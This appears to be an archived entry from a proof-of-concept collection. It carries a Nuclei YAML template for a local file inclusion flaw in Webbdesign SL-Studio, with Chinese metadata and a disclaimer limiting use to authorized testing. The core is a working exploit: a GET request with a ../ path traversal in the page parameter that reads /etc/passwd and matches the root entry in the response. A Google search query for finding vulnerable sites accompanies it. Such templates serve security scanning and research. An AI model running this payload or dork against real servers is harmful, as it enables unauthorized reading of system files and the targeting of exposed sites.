---
title: 'sl-studio-lfi: Webbdesign SL-Studio - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Webbdesign SL Studio
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sl-studio-lfi.yaml
biupoc_url: https://poc.biu.life/ti/cFvrAhnoEHMtwJaYzP-1nCHM4i4Rvx1t-lmJgbOfamT_Bdh1u_LeLXKRS9HfcLajOuPa0QvTcMk7de-tN-0ey18heeFY7bY_n9w7LkN6bA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sl-studio-lfi.yaml
- https://github.com/bahaabdelwahed/Webbdesign-SL-Studio-LFI
- https://cxsecurity.com/issue/WLB-2018110187
---

# sl-studio-lfi: Webbdesign SL-Studio - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cFvrAhnoEHMtwJaYzP-1nCHM4i4Rvx1t-lmJgbOfamT_Bdh1u_LeLXKRS9HfcLajOuPa0QvTcMk7de-tN-0ey18heeFY7bY_n9w7LkN6bA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Webbdesign SL Studio
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Webbdesign SL-Studio is vulnerable to local file inclusion.

## PoC

```yaml
id: sl-studio-lfi

info:
  name: Webbdesign SL-Studio - Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: Webbdesign SL-Studio is vulnerable to local file inclusion.
  reference:
    - https://cxsecurity.com/issue/WLB-2018110187
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
    google-query: 'inurl:index.php?page= intext:Webbdesign: SL-Studio.'
  tags: slstudio,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/index.php?page=../../../../../../../../../../etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:[x*]:0:0"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502200b05789301c1bc342f8d707133eca7846636abf859ceb298719ce597ee4b133a022100b8e3c9ae680e3b5b329f92c4f0513eb56f40ad5c7309abf50371e7ecc5bc2ca5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sl-studio-lfi-webbdesign-sl-studio-local-file-inclusion.yaml`](../../pocs/2025/2025_sl-studio-lfi-webbdesign-sl-studio-local-file-inclusion.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/sl-studio-lfi.yaml
- https://github.com/bahaabdelwahed/Webbdesign-SL-Studio-LFI
- https://cxsecurity.com/issue/WLB-2018110187
